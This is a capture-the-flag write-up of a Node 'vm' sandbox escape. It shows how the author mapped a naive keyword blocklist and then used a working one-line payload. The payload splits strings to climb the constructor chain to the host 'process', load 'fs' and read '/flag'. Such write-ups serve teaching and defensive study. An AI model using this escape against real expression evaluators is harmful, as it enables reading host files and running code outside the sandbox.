# paperdesk expressions

Misc, hard, 500 pts. A JS vm sandbox escape.

Flag: `rectf26{b7716a96d070b5f6ac0792e4c726d963}`

## What it is

A sandboxed expression evaluator over nc. You send one JavaScript expression per connection and it gets compiled in a fresh Node `vm` context, with the usual escape words blocked beforehand and the flag's at `/flag`.

```
paperdesk expressions 2.0 (sandboxed)
One expression per line.
>
```

The whole thing rests on one fact, Node's `vm` module is not a real sandbox. The Node docs literally say don't use it for untrusted code. So the only real obstacle is the word filter.

## Probing the filter

I got deepseek to write a python probe that opens a connection per word and classifies the response. The important thing I learned is the server gives two different "no" messages and they mean different things:

- `blocked: X is not allowed` means it's on the source blocklist and the text got rejected before running. e.g. process, require, Function, eval, constructor, flag.
- `error: X is not defined` means it's NOT filtered and just doesn't exist as a global inside the sandbox. e.g. fs, mainModule, readFileSync.

That distinction is the key because the `error: not defined` ones aren't blocked at all and just need reaching from the host side after I escape. So `fs`/`readFileSync` were always usable since I just had to get to the real `process` first.

Also `this.constructor` was blocked but `this['con'+'structor']` wasn't, which proves it's a naive substring filter.

Blocklisted, global and globalThis and process and require and module and Function and eval and constructor and flag. Allowed and present, this and console and Reflect and Proxy and Symbol.

## The escape

Classic Node vm escape, you walk the constructor chain to reach the host Function constructor then use that to get the real `process` then require fs and read the flag. To beat the substring filter I split every blocked word and use bracket access:

```js
this['con'+'stru'+'ctor']['con'+'stru'+'ctor']('ret'+'urn pro'+'cess')()['main'+'Mo'+'dule']['req'+'uire']('f'+'s')['readF'+'ileSync']('/'+'fl'+'ag')+''
```

Breaking that down:
- `this['con'+'stru'+'ctor']` -> Object
- `['con'+'stru'+'ctor']` -> Function constructor
- `('ret'+'urn pro'+'cess')()` -> the host process object
- `['main'+'Mo'+'dule']['req'+'uire']('f'+'s')` -> require('fs')
- `['readF'+'ileSync']('/'+'fl'+'ag')` -> readFileSync('/flag')
- `+''` -> turn the Buffer into a string so it prints

No arrow functions because `=>` is blocked and no template literals because `${` is blocked so `Function("return ...")` and plain string concat is the way.

Sent it:

```
> this['con'+'stru'+'ctor']['con'+'stru'+'ctor']('ret'+'urn pro'+'cess')()['main'+'Mo'+'dule']['req'+'uire']('f'+'s')['readF'+'ileSync']('/'+'fl'+'ag')+''
rectf26{b7716a96d070b5f6ac0792e4c726d963}
```

Flag: `rectf26{b7716a96d070b5f6ac0792e4c726d963}`

## Notes

vm is not a jail and the two kinds of rejection (blocked vs not-defined) are completely different problems so don't confuse "filtered" with "doesn't exist".
